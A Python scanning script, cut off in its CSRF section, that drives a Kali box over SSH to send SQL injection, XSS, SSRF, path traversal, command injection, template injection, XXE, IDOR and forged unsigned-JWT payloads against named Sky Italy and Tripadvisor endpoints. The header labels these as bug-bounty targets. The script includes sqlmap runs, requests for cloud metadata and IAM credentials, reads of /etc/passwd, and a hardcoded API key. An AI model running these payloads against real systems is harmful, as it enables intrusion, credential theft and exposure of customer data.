#!/usr/bin/env python3
"""
OWASP Top 10+ Full Deep Vulnerability Scan
===========================================
Covers: SQLi, XSS, SSRF, LFI, RCE, SSTI, XXE, IDOR, CSRF, 
        Command Injection, Path Traversal, Deserialization,
        JWT attacks, Parameter Pollution, CRLF, WebSocket

Targets: Sky Italy VDP + Tripadvisor (Bugcrowd)
"""
import paramiko, json, time, sys, urllib.parse, re

KALI = "192.168.1.77"
FINDINGS = []

def ssh_cmd(cmd, timeout=25):
    try:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(KALI, 22, "kali", "kali", timeout=10)
        stdin, stdout, stderr = c.exec_command(cmd, timeout=timeout)
        out = stdout.read().decode(errors='replace').strip()
        c.close()
        return out
    except Exception as e:
        return f"[ERROR] {e}"

def log_finding(target, vuln_type, severity, detail, evidence=""):
    f = {"target": target, "type": vuln_type, "severity": severity, 
         "detail": detail, "evidence": evidence}
    FINDINGS.append(f)
    print(f"\n  [!!!] {severity} FINDING: {vuln_type}")
    print(f"        Target: {target}")
    print(f"        Detail: {detail[:300]}")
    if evidence:
        print(f"        Evidence: {evidence[:200]}")

def banner(n, title):
    print(f"\n{'='*65}")
    print(f"  [{n}] {title}")
    print(f"{'='*65}")

# ============================================================
# TARGET CATALOG — All discovered attack surface
# ============================================================
SKY_TARGETS = {
    "auth":       "https://auth.sky.it",
    "www":        "https://www.sky.it",
    "skygo":      "https://skygo.sky.it", 
    "abbonamento":"https://abbonamento.sky.it",
    "agent":      "https://agentinterface.sky.it",
    "adsmanager": "https://adsmanager.sky.it",
    "advmanager": "https://advertisingmanager.sky.it",
    "agenda":     "https://agenda.apid.sky.it",
    "voting":     "https://voting.sky.it",
    "community":  "https://community.sky.it",
}

TA_TARGETS = {
    "www":       "https://www.tripadvisor.com",
    "api":       "https://api.content.tripadvisor.com",
    "service":   "https://service.platform.tripadvisor.com",
    "tamg":      "https://api.production.cde.tamg.cloud",
}

TA_KEY = "adf6d1b8-0aca-4b0c-a492-50530aadd7aa"

# ============================================================
# A1: SQL INJECTION — Deep Testing
# ============================================================
banner("A1", "SQL INJECTION — Deep Testing (Error-based, Blind, Time-based)")

sqli_payloads = [
    # Error-based
    ("'", "single_quote"),
    ("\"", "double_quote"),
    ("' OR '1'='1", "or_true"),
    ("' OR '1'='1'--", "or_true_comment"),
    ("1' ORDER BY 100--", "order_by"),
    ("1 UNION SELECT NULL--", "union_null"),
    ("1 UNION SELECT NULL,NULL--", "union_null2"),
    ("1' AND 1=CONVERT(int,(SELECT @@version))--", "mssql_version"),
    ("1' AND extractvalue(1,concat(0x7e,(SELECT version())))--", "mysql_extractvalue"),
    ("') OR ('1'='1", "bracket_or"),
    # Time-based blind
    ("1' AND SLEEP(5)--", "mysql_sleep"),
    ("1'; WAITFOR DELAY '0:0:5'--", "mssql_waitfor"),
    ("1' AND pg_sleep(5)--", "pg_sleep"),
    # Boolean-based blind
    ("1' AND '1'='1", "bool_true"),
    ("1' AND '1'='2", "bool_false"),
]

# Sky Italy SQLi targets
sky_sqli_endpoints = [
    # auth.sky.it
    ("POST", "https://auth.sky.it/oauth/token", "grant_type=password&username={PAYLOAD}&password=test", "form"),
    ("POST", "https://auth.sky.it/oauth/token", "grant_type=authorization_code&code={PAYLOAD}&redirect_uri=https://sky.it", "form"),
    ("GET",  "https://auth.sky.it/login/?returnUrl={PAYLOAD}", None, "url"),
    # www.sky.it
    ("GET",  "https://www.sky.it/cerca?q={PAYLOAD}", None, "url"),
    ("GET",  "https://www.sky.it/search?q={PAYLOAD}", None, "url"),
    # community.sky.it
    ("GET",  "https://community.sky.it/s/searchobject?q={PAYLOAD}", None, "url"),
    # agenda.apid.sky.it
    ("GET",  "https://agenda.apid.sky.it/api/events?q={PAYLOAD}", None, "url"),
    ("GET",  "https://agenda.apid.sky.it/?search={PAYLOAD}", None, "url"),
    # voting.sky.it
    ("GET",  "https://voting.sky.it/api/vote?id={PAYLOAD}", None, "url"),
    # adsmanager.sky.it
    ("GET",  "https://adsmanager.sky.it/api/campaigns?id={PAYLOAD}", None, "url"),
]

# Tripadvisor SQLi targets
ta_sqli_endpoints = [
    ("GET", f"https://api.content.tripadvisor.com/api/v1/location/search?key={TA_KEY}&searchQuery={{PAYLOAD}}", None, "url"),
    ("GET", f"https://api.content.tripadvisor.com/api/v1/location/{{PAYLOAD}}/details?key={TA_KEY}", None, "url"),
    ("GET",  "https://www.tripadvisor.com/Search?q={PAYLOAD}", None, "url"),
    ("GET",  "https://www.tripadvisor.com/TypeAheadJson?action=API&types=geo&query={PAYLOAD}", None, "url"),
    ("GET",  "https://www.tripadvisor.com/data/1.0/location/{PAYLOAD}", None, "url"),
]

all_sqli = sky_sqli_endpoints + ta_sqli_endpoints

print(f"  Testing {len(all_sqli)} endpoints x {len(sqli_payloads)} payloads...")

for method, url_template, body_template, param_type in all_sqli:
    for payload, payload_name in sqli_payloads[:7]:  # Focus on error-based first
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        if method == "GET":
            cmd = f"curl -sk -o /tmp/sqli_resp.txt -w '%{{http_code}} %{{time_total}}' '{url}' 2>/dev/null"
        elif body_template:
            body = body_template.replace("{PAYLOAD}", encoded)
            cmd = f"curl -sk -X POST -o /tmp/sqli_resp.txt -w '%{{http_code}} %{{time_total}}' -d '{body}' '{url}' 2>/dev/null"
        else:
            cmd = f"curl -sk -o /tmp/sqli_resp.txt -w '%{{http_code}} %{{time_total}}' '{url}' 2>/dev/null"

        r = ssh_cmd(cmd, timeout=20)
        if "[ERROR]" in r:
            continue
            
        parts = r.split()
        code = parts[0] if parts else "?"
        resp_time = float(parts[1]) if len(parts) > 1 else 0

        # Check for SQL error signatures in response
        r2 = ssh_cmd(
            "cat /tmp/sqli_resp.txt 2>/dev/null | "
            "grep -oiE '(sql syntax|mysql_|ORA-[0-9]+|postgresql|sqlite|"
            "Microsoft OLE DB|unclosed quotation|quoted string|"
            "syntax error at|pg_query|mysql_fetch|"
            "SQLSTATE|SQL Server|MariaDB|"
            "Division by zero|You have an error|"
            "supplied argument is not a valid|"
            "Warning.*mysql_|Warning.*pg_|Warning.*sqlite|"
            "Microsoft SQL Native Client|"
            "Unclosed quotation mark|Incorrect syntax near|"
            "ERROR:.*syntax error|unterminated quoted string)' 2>/dev/null | head -5",
            timeout=10
        )
        
        if r2 and "[ERROR]" not in r2 and len(r2) > 3:
            domain = url.split("/")[2]
            log_finding(domain, "sql_injection", "CRITICAL", 
                       f"SQL error triggered with payload '{payload}' on {method} {url[:80]}",
                       r2)
        
        # Time-based: check if response took > 4.5s (indicates sleep worked)
        if "sleep" in payload_name.lower() or "waitfor" in payload_name.lower() or "pg_sleep" in payload_name.lower():
            if resp_time > 4.5:
                domain = url.split("/")[2]
                log_finding(domain, "blind_sql_injection_time", "CRITICAL",
                           f"Time-based blind SQLi! Response took {resp_time}s with payload '{payload}'",
                           f"URL: {url[:100]}")

    # Print progress
    domain = url_template.split("/")[2]
    print(f"  [*] Tested: {method} {domain}... ({payload_name})")

# Also use sqlmap on key endpoints via Kali
banner("A1b", "SQL INJECTION — sqlmap Automated Testing")

sqlmap_targets = [
    f"https://auth.sky.it/oauth/token --data='grant_type=password&username=test&password=test' --level=3 --risk=2",
    f"https://www.tripadvisor.com/Search?q=test --level=2 --risk=1",
    f"https://api.content.tripadvisor.com/api/v1/location/search?key={TA_KEY}&searchQuery=test --level=2 --risk=1",
    f"https://agenda.apid.sky.it/?search=test --level=2 --risk=1",
    f"https://community.sky.it/s/searchobject?q=test --level=2 --risk=1",
]

for target in sqlmap_targets:
    domain = target.split("/")[2]
    print(f"  [*] sqlmap on {domain}...")
    r = ssh_cmd(
        f"timeout 60 sqlmap -u '{target}' --batch --random-agent "
        f"--tamper=space2comment --threads=3 --timeout=10 "
        f"--technique=BEUST --output-dir=/tmp/sqlmap_{domain.replace('.','_')} "
        f"2>/dev/null | tail -20",
        timeout=65
    )
    if r:
        # Check for vulnerabilities found
        if "is vulnerable" in r.lower() or "injectable" in r.lower():
            log_finding(domain, "sql_injection_sqlmap", "CRITICAL",
                       f"sqlmap confirmed SQLi on {domain}", r[:300])
        print(f"    {r[:300]}")

# ============================================================
# A2: XSS — Reflected, Stored, DOM-based
# ============================================================
banner("A2", "CROSS-SITE SCRIPTING (XSS) — Reflected, DOM, Stored")

xss_payloads = [
    ("<script>alert(1)</script>", "basic_script"),
    ("<img src=x onerror=alert(1)>", "img_onerror"),
    ("<svg/onload=alert(1)>", "svg_onload"),
    ("javascript:alert(1)", "javascript_proto"),
    ("\"><script>alert(1)</script>", "break_attr"),
    ("'-alert(1)-'", "js_context"),
    ("{{7*7}}", "template_expr"),  # Also for SSTI
    ("${7*7}", "template_literal"),
    ("<details open ontoggle=alert(1)>", "details_ontoggle"),
    ("'><marquee onstart=alert(1)>", "marquee"),
    ("<iframe srcdoc='<script>alert(1)</script>'>", "iframe_srcdoc"),
    ("jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//", "polyglot"),
]

xss_endpoints = [
    # Sky Italy — search & input endpoints
    ("https://www.sky.it/cerca?q={PAYLOAD}", "www.sky.it search"),
    ("https://www.sky.it/search?q={PAYLOAD}", "www.sky.it search2"),
    ("https://auth.sky.it/login/?returnUrl={PAYLOAD}", "auth.sky.it returnUrl"),
    ("https://auth.sky.it/login/?redirect={PAYLOAD}", "auth.sky.it redirect"),
    ("https://auth.sky.it/login/?next={PAYLOAD}", "auth.sky.it next"),
    ("https://community.sky.it/s/searchobject?q={PAYLOAD}", "community search"),
    ("https://agenda.apid.sky.it/?search={PAYLOAD}", "agenda search"),
    ("https://voting.sky.it/?q={PAYLOAD}", "voting search"),
    ("https://advertisingmanager.sky.it/?q={PAYLOAD}", "advmanager search"),
    # Tripadvisor
    ("https://www.tripadvisor.com/Search?q={PAYLOAD}", "TA search"),
    ("https://www.tripadvisor.com/TypeAheadJson?action=API&types=geo&query={PAYLOAD}", "TA typeahead"),
    (f"https://api.content.tripadvisor.com/api/v1/location/search?key={TA_KEY}&searchQuery={{PAYLOAD}}", "TA API search"),
]

for url_template, ep_name in xss_endpoints:
    for payload, pname in xss_payloads[:6]:  # Top 6 payloads
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        r = ssh_cmd(
            f"curl -sk '{url}' 2>/dev/null | head -c 50000 > /tmp/xss_resp.txt; "
            f"cat /tmp/xss_resp.txt | grep -c '{payload[:15]}' 2>/dev/null",
            timeout=20
        )
        
        if r and "[ERROR]" not in r:
            try:
                count = int(r.strip())
                if count > 0:
                    # Payload reflected! Check context
                    r2 = ssh_cmd(
                        f"cat /tmp/xss_resp.txt | grep -i '{payload[:15]}' | head -3",
                        timeout=10
                    )
                    # Check if it's in HTML context (not encoded)
                    r3 = ssh_cmd(
                        f"cat /tmp/xss_resp.txt | "
                        f"grep -oiE '<script>alert|onerror=alert|onload=alert|javascript:alert' | head -3",
                        timeout=10
                    )
                    if r3 and len(r3) > 3:
                        domain = url_template.split("/")[2]
                        log_finding(domain, "reflected_xss", "HIGH",
                                   f"XSS payload reflected unencoded: {pname} on {ep_name}",
                                   f"Reflected: {r3}")
                    else:
                        print(f"  [?] {ep_name}: Reflected but may be encoded ({pname})")
            except ValueError:
                pass

    print(f"  [*] XSS tested: {ep_name}")

# DOM-based XSS check on SPA pages
print("\n  [*] DOM-based XSS analysis on SPAs...")
spa_targets = [
    ("https://auth.sky.it/", "auth.sky.it"),
    ("https://abbonamento.sky.it/", "abbonamento.sky.it"),
    ("https://skygo.sky.it/", "skygo.sky.it"),
]

for url, name in spa_targets:
    r = ssh_cmd(
        f"curl -sk '{url}' 2>/dev/null | "
        f"grep -oiE '(document\\.location|window\\.location|location\\.href|"
        f"location\\.hash|location\\.search|innerHTML|outerHTML|"
        f"document\\.write|eval\\(|setTimeout\\(|setInterval\\(|"
        f"\\$\\(location|URLSearchParams|getParameter|fromCharCode)' | "
        f"sort -u | head -20",
        timeout=15
    )
    if r and "[ERROR]" not in r:
        sinks = r.split("\n")
        print(f"    {name} — DOM sinks: {', '.join(sinks[:10])}")
        if any(s in r for s in ["innerHTML", "document.write", "eval("]):
            print(f"    [!] Potential DOM XSS sinks found in {name}!")

# ============================================================
# A3: SSRF — Server-Side Request Forgery
# ============================================================
banner("A3", "SERVER-SIDE REQUEST FORGERY (SSRF)")

ssrf_payloads = [
    ("http://169.254.169.254/latest/meta-data/", "aws_metadata"),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "aws_iam"),
    ("http://metadata.google.internal/computeMetadata/v1/", "gcp_metadata"),
    ("http://169.254.169.254/metadata/v1/", "do_metadata"),
    ("http://127.0.0.1:22/", "localhost_ssh"),
    ("http://127.0.0.1:6379/", "localhost_redis"),
    ("http://127.0.0.1:11211/", "localhost_memcached"),
    ("http://127.0.0.1:9200/", "localhost_elasticsearch"),
    ("http://[::1]/", "ipv6_localhost"),
    ("http://0177.0.0.1/", "octal_localhost"),
    ("http://2130706433/", "decimal_localhost"),
    ("http://0x7f000001/", "hex_localhost"),
    ("http://localtest.me/", "dns_rebind"),
    ("file:///etc/passwd", "file_proto"),
    ("gopher://127.0.0.1:6379/_INFO", "gopher_redis"),
    ("dict://127.0.0.1:6379/", "dict_redis"),
]

ssrf_endpoints = [
    # Sky Italy
    ("https://auth.sky.it/oauth/authorize?redirect_uri={PAYLOAD}&response_type=code&client_id=test", "auth oauth redirect"),
    ("https://www.sky.it/api/proxy?url={PAYLOAD}", "www proxy"),
    ("https://www.sky.it/api/fetch?url={PAYLOAD}", "www fetch"),
    ("https://www.sky.it/api/image?url={PAYLOAD}", "www image"),
    ("https://advertisingmanager.sky.it/api/preview?url={PAYLOAD}", "advmanager preview"),
    ("https://agenda.apid.sky.it/api/webhook?url={PAYLOAD}", "agenda webhook"),
    # Tripadvisor
    ("https://www.tripadvisor.com/img?url={PAYLOAD}", "TA img"),
    ("https://www.tripadvisor.com/media/photo-s/?url={PAYLOAD}", "TA media"),
    ("https://www.tripadvisor.com/data/1.0/proxy?url={PAYLOAD}", "TA proxy"),
]

for url_template, ep_name in ssrf_endpoints:
    for payload, pname in ssrf_payloads[:5]:  # Top 5 payloads
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        r = ssh_cmd(
            f"curl -sk -o /tmp/ssrf_resp.txt -w '%{{http_code}} %{{size_download}}' "
            f"'{url}' 2>/dev/null",
            timeout=15
        )
        if "[ERROR]" in r:
            continue
            
        parts = r.split()
        code = parts[0] if parts else "?"
        size = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
        
        if code == "200" and size > 50:
            # Check response for metadata/sensitive content
            r2 = ssh_cmd(
                "cat /tmp/ssrf_resp.txt 2>/dev/null | "
                "grep -oiE '(ami-id|instance-id|iam|security-credentials|"
                "root:x:|/bin/bash|redis_version|elasticsearch|memcached)' | head -5",
                timeout=10
            )
            if r2 and len(r2) > 3:
                domain = url_template.split("/")[2]
                log_finding(domain, "ssrf", "CRITICAL",
                           f"SSRF confirmed! {pname} on {ep_name}", r2)
            elif size > 200:
                print(f"  [?] {ep_name} ({pname}): {code} {size}B — needs manual review")
        
    print(f"  [*] SSRF tested: {ep_name}")

# ============================================================
# A4: LFI / Path Traversal
# ============================================================
banner("A4", "LOCAL FILE INCLUSION / PATH TRAVERSAL")

lfi_payloads = [
    ("../../../etc/passwd", "basic_lfi"),
    ("....//....//....//etc/passwd", "double_dot_bypass"),
    ("..%2f..%2f..%2fetc%2fpasswd", "url_encoded"),
    ("..%252f..%252f..%252fetc%252fpasswd", "double_encoded"),
    ("....\\....\\....\\windows\\win.ini", "windows_lfi"),
    ("/etc/passwd%00", "null_byte"),
    ("php://filter/convert.base64-encode/resource=/etc/passwd", "php_filter"),
    ("file:///etc/passwd", "file_wrapper"),
    ("/proc/self/environ", "proc_environ"),
    ("/proc/self/cmdline", "proc_cmdline"),
    ("....//....//etc/shadow", "shadow_file"),
    ("..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "windows_hosts"),
]

lfi_endpoints = [
    # Sky Italy
    ("https://www.sky.it/api/page?path={PAYLOAD}", "www page path"),
    ("https://www.sky.it/?page={PAYLOAD}", "www page param"),
    ("https://www.sky.it/api/content/{PAYLOAD}", "www content"),
    ("https://auth.sky.it/assets/{PAYLOAD}", "auth assets"),
    ("https://skygo.sky.it/{PAYLOAD}", "skygo path"),
    ("https://abbonamento.sky.it/{PAYLOAD}", "abbonamento path"),
    ("https://agenda.apid.sky.it/api/{PAYLOAD}", "agenda api"),
    ("https://advertisingmanager.sky.it/{PAYLOAD}", "advmanager path"),
    ("https://agentinterface.sky.it/{PAYLOAD}", "agent path"),
    # Tripadvisor
    ("https://www.tripadvisor.com/{PAYLOAD}", "TA path"),
    ("https://www.tripadvisor.com/data/1.0/{PAYLOAD}", "TA data"),
    ("https://service.platform.tripadvisor.com/{PAYLOAD}", "TA service"),
]

for url_template, ep_name in lfi_endpoints:
    for payload, pname in lfi_payloads[:5]:
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        r = ssh_cmd(
            f"curl -sk '{url}' 2>/dev/null | "
            f"grep -oiE '(root:x:|\\[fonts\\]|\\[extensions\\]|DOCUMENT_ROOT|"
            f"PATH=|HOME=|SHELL=|bin/bash|bin/sh|sbin/nologin)' | head -5",
            timeout=15
        )
        if r and "[ERROR]" not in r and len(r) > 3:
            domain = url_template.split("/")[2]
            log_finding(domain, "lfi_path_traversal", "CRITICAL",
                       f"LFI confirmed with {pname} on {ep_name}!", r)

    print(f"  [*] LFI tested: {ep_name}")

# ============================================================
# A5: RCE / COMMAND INJECTION
# ============================================================
banner("A5", "REMOTE CODE EXECUTION / COMMAND INJECTION")

rce_payloads = [
    (";id", "semicolon_id"),
    ("|id", "pipe_id"),
    ("$(id)", "subshell_id"),
    ("`id`", "backtick_id"),
    (";cat /etc/passwd", "cat_passwd"),
    ("||ping -c 3 127.0.0.1", "or_ping"),
    ("\nid\n", "newline_id"),
    (";sleep 5", "sleep_5"),
    ("$(sleep 5)", "subshell_sleep"),
    ("{system,id}", "bash_brace"),
]

rce_endpoints = [
    # Sky Italy — any param that might be processed server-side
    ("POST", "https://auth.sky.it/oauth/token", "grant_type=password&username={PAYLOAD}&password=test", "auth token"),
    ("GET",  "https://agenda.apid.sky.it/?cmd={PAYLOAD}", None, "agenda cmd"),
    ("GET",  "https://agenda.apid.sky.it/api/exec?q={PAYLOAD}", None, "agenda exec"),
    ("GET",  "https://www.sky.it/api/ping?host={PAYLOAD}", None, "www ping"),
    ("GET",  "https://advertisingmanager.sky.it/api/test?q={PAYLOAD}", None, "advmanager test"),
    # Tripadvisor
    ("GET",  "https://service.platform.tripadvisor.com/api/exec?cmd={PAYLOAD}", None, "TA exec"),
]

for method, url_template, body_template, ep_name in rce_endpoints:
    for payload, pname in rce_payloads[:5]:
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        if method == "GET":
            cmd = f"curl -sk -o /tmp/rce_resp.txt -w '%{{http_code}} %{{time_total}}' '{url}' 2>/dev/null"
        else:
            body = body_template.replace("{PAYLOAD}", encoded) if body_template else ""
            cmd = f"curl -sk -X POST -o /tmp/rce_resp.txt -w '%{{http_code}} %{{time_total}}' -d '{body}' '{url}' 2>/dev/null"
        
        r = ssh_cmd(cmd, timeout=20)
        if "[ERROR]" in r:
            continue
            
        parts = r.split()
        code = parts[0] if parts else "?"
        resp_time = float(parts[1]) if len(parts) > 1 else 0
        
        # Check for command output
        r2 = ssh_cmd(
            "cat /tmp/rce_resp.txt 2>/dev/null | "
            "grep -oiE '(uid=[0-9]+|root:x:|www-data|apache|nginx|"
            "Linux.*GNU|Darwin.*Kernel)' | head -5",
            timeout=10
        )
        if r2 and len(r2) > 3:
            domain = url_template.split("/")[2]
            log_finding(domain, "rce_command_injection", "CRITICAL",
                       f"Command execution confirmed with {pname} on {ep_name}!", r2)
        
        # Time-based detection
        if "sleep" in pname and resp_time > 4.5:
            domain = url_template.split("/")[2]
            log_finding(domain, "blind_rce_time", "CRITICAL",
                       f"Blind RCE via sleep! Response took {resp_time}s on {ep_name}",
                       f"Payload: {payload}")

    print(f"  [*] RCE tested: {ep_name}")

# ============================================================
# A6: SSTI — Server-Side Template Injection
# ============================================================
banner("A6", "SERVER-SIDE TEMPLATE INJECTION (SSTI)")

ssti_payloads = [
    ("{{7*7}}", "49", "jinja2/twig"),
    ("${7*7}", "49", "freemarker/velocity"),
    ("{{7*'7'}}", "7777777", "jinja2"),
    ("<%= 7*7 %>", "49", "erb"),
    ("#{7*7}", "49", "ruby/java"),
    ("${T(java.lang.Runtime).getRuntime().exec('id')}", "java_rce", "spring_el"),
    ("{{config}}", "SECRET_KEY", "flask_config"),
    ("{{self.__init__.__globals__}}", "os", "python_globals"),
    ("@(1+2)", "3", "razor"),
    ("*{7*7}", "49", "thymeleaf"),
]

ssti_endpoints = [
    "https://www.sky.it/cerca?q={PAYLOAD}",
    "https://www.sky.it/search?q={PAYLOAD}",
    "https://auth.sky.it/login/?returnUrl={PAYLOAD}",
    "https://agenda.apid.sky.it/?search={PAYLOAD}",
    "https://advertisingmanager.sky.it/?q={PAYLOAD}",
    "https://community.sky.it/s/searchobject?q={PAYLOAD}",
    "https://www.tripadvisor.com/Search?q={PAYLOAD}",
    "https://www.tripadvisor.com/TypeAheadJson?action=API&types=geo&query={PAYLOAD}",
]

for url_template in ssti_endpoints:
    for payload, expected, engine in ssti_payloads[:5]:
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        r = ssh_cmd(
            f"curl -sk '{url}' 2>/dev/null | head -c 50000",
            timeout=15
        )
        
        if r and "[ERROR]" not in r:
            if expected in r and expected not in payload:
                domain = url_template.split("/")[2]
                log_finding(domain, "ssti", "CRITICAL",
                           f"SSTI ({engine}) confirmed! Payload '{payload}' evaluated to '{expected}'",
                           f"URL: {url[:100]}")
            elif "SECRET_KEY" in r or "__globals__" in r:
                domain = url_template.split("/")[2]
                log_finding(domain, "ssti_config_leak", "HIGH",
                           f"SSTI config leak with {engine}!", r[:200])

    domain = url_template.split("/")[2]
    print(f"  [*] SSTI tested: {domain}")

# ============================================================
# A7: XXE — XML External Entity
# ============================================================
banner("A7", "XML EXTERNAL ENTITY (XXE)")

xxe_payloads = [
    # Standard XXE
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
     "standard_xxe"),
    # Parameter entity XXE
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><foo>test</foo>',
     "parameter_xxe"),
    # XXE with CDATA
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo><![CDATA[&xxe;]]></foo>',
     "cdata_xxe"),
    # Blind XXE (OOB) - using Burp Collaborator alternative
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
     "blind_xxe_aws"),
    # SVG XXE
    ('<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>',
     "svg_xxe"),
]

xxe_endpoints = [
    # Sky Italy
    ("https://auth.sky.it/oauth/token", "auth.sky.it oauth"),
    ("https://auth.sky.it/api/login", "auth.sky.it login"),
    ("https://www.sky.it/api/data", "www.sky.it api"),
    ("https://agenda.apid.sky.it/api/events", "agenda.apid api"),
    ("https://advertisingmanager.sky.it/api/upload", "advmanager upload"),
    ("https://adsmanager.sky.it/api/campaign", "adsmanager campaign"),
    # Tripadvisor
    ("https://service.platform.tripadvisor.com/api/data", "TA service"),
    ("https://www.tripadvisor.com/data/1.0/batch", "TA batch"),
]

for url, ep_name in xxe_endpoints:
    for payload, pname in xxe_payloads[:3]:
        r = ssh_cmd(
            f"curl -sk -X POST -H 'Content-Type: application/xml' "
            f"-H 'Content-Type: text/xml' "
            f"-d '{payload}' '{url}' 2>/dev/null | head -c 5000",
            timeout=15
        )
        
        if r and "[ERROR]" not in r:
            if "root:x:" in r or "/bin/bash" in r or "ami-id" in r:
                domain = url.split("/")[2]
                log_finding(domain, "xxe", "CRITICAL",
                           f"XXE confirmed with {pname} on {ep_name}!", r[:200])
            elif "error" in r.lower() and ("xml" in r.lower() or "parse" in r.lower()):
                print(f"  [?] {ep_name} ({pname}): XML parsing detected — {r[:100]}")

    # Also test JSON-to-XML conversion
    r = ssh_cmd(
        f"curl -sk -X POST -H 'Content-Type: application/xml' "
        f"-d '<?xml version=\"1.0\"?><root><test>hello</test></root>' "
        f"'{url}' 2>/dev/null | head -c 1000",
        timeout=10
    )
    if r and "xml" not in r.lower() and len(r) > 10 and "error" not in r.lower()[:20]:
        print(f"  [?] {ep_name}: Accepts XML ({r[:80]})")

    print(f"  [*] XXE tested: {ep_name}")

# ============================================================
# A8: IDOR / BOLA — Insecure Direct Object Reference
# ============================================================
banner("A8", "IDOR / BOLA — Insecure Direct Object Reference")

# Test sequential ID enumeration on authenticated endpoints
print("  [*] Testing Tripadvisor user ID enumeration...")
for uid in ["1", "2", "100", "1000", "999999", "0", "-1"]:
    r = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' "
        f"'https://www.tripadvisor.com/MemberOverlay?uid={uid}' 2>/dev/null",
        timeout=10
    )
    if r:
        parts = r.split()
        code = parts[0] if parts else "?"
        size = parts[1] if len(parts) > 1 else "?"
        if code == "200" and int(size if size.isdigit() else 0) > 100:
            r2 = ssh_cmd(
                f"curl -sk 'https://www.tripadvisor.com/MemberOverlay?uid={uid}' 2>/dev/null | "
                f"grep -oiE '(email|phone|address|name|member|profile)' | sort -u | head -5",
                timeout=10
            )
            print(f"    uid={uid}: {code} {size}B — fields: {r2}")

# Test Sky Italy customer IDs
print("  [*] Testing Sky Italy IDOR...")
sky_idor = [
    ("https://abbonamento.sky.it/api/customer/{ID}", "customer"),
    ("https://abbonamento.sky.it/api/subscription/{ID}", "subscription"),
    ("https://abbonamento.sky.it/api/invoice/{ID}", "invoice"),
    ("https://auth.sky.it/api/user/{ID}", "user"),
]

for url_template, rtype in sky_idor:
    for test_id in ["1", "100", "1000", "admin"]:
        url = url_template.replace("{ID}", test_id)
        r = ssh_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' '{url}' 2>/dev/null",
            timeout=10
        )
        if r and "[ERROR]" not in r:
            parts = r.split()
            code = parts[0] if parts else "?"
            size = parts[1] if len(parts) > 1 else "?"
            if code == "200" and int(size if size.isdigit() else 0) > 50:
                r2 = ssh_cmd(f"curl -sk '{url}' 2>/dev/null | head -c 500", timeout=10)
                log_finding("abbonamento.sky.it" if "abbonamento" in url else "auth.sky.it",
                           "idor", "HIGH", f"IDOR on {rtype} endpoint with id={test_id}", r2[:200])
                print(f"    {rtype} id={test_id}: {code} {size}B")

# ============================================================
# A9: JWT / Authentication Bypass
# ============================================================
banner("A9", "JWT / AUTHENTICATION BYPASS")

# Check for JWT tokens in responses
print("  [*] Checking for JWT tokens...")
jwt_sources = [
    "https://auth.sky.it/",
    "https://auth.sky.it/login/",
    "https://skygo.sky.it/",
    "https://abbonamento.sky.it/",
]

for url in jwt_sources:
    r = ssh_cmd(
        f"curl -sk -D- '{url}' 2>/dev/null | "
        f"grep -oiE '(eyJ[A-Za-z0-9_-]{{20,}}\\.eyJ[A-Za-z0-9_-]{{20,}})' | head -3",
        timeout=15
    )
    if r and "eyJ" in r:
        print(f"    JWT found on {url}: {r[:80]}...")
        # Try to decode header
        try:
            import base64
            header = r.split(".")[0]
            # Add padding
            header += "=" * (4 - len(header) % 4)
            decoded = base64.urlsafe_b64decode(header).decode()
            print(f"    JWT Header: {decoded}")
            if '"alg":"none"' in decoded.lower() or '"alg":"hs256"' in decoded.lower():
                log_finding(url, "jwt_weak_alg", "HIGH", f"Weak JWT algorithm: {decoded}")
        except:
            pass

# Test none algorithm bypass
print("  [*] Testing JWT none algorithm bypass...")
# Create a JWT with alg:none
import base64
fake_header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
fake_payload = base64.urlsafe_b64encode(b'{"sub":"admin","role":"admin","iat":1709000000}').decode().rstrip("=")
fake_jwt = f"{fake_header}.{fake_payload}."

jwt_test_endpoints = [
    ("https://auth.sky.it/api/me", "auth.sky.it"),
    ("https://abbonamento.sky.it/api/user", "abbonamento.sky.it"),
    ("https://skygo.sky.it/api/user", "skygo.sky.it"),
    ("https://service.platform.tripadvisor.com/api/user", "TA service"),
]

for url, name in jwt_test_endpoints:
    r = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}}' "
        f"-H 'Authorization: Bearer {fake_jwt}' '{url}' 2>/dev/null",
        timeout=10
    )
    r2 = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}}' '{url}' 2>/dev/null",
        timeout=10
    )
    if r != r2 and r == "200":
        log_finding(name, "jwt_none_bypass", "CRITICAL",
                   f"JWT none algorithm accepted! Unauthenticated response: {r2}, With fake JWT: {r}")
    print(f"    {name}: no-auth={r2}, fake-jwt={r}")

# ============================================================
# A10: CSRF Testing
# ============================================================
banner("A10", "CROSS-SITE REQUEST FORGERY (CSRF)")

# Check for CSRF token presence on state-changing actions
csrf_targets = [
    ("https://auth.sky.it/login/", "auth.sky.it login"),
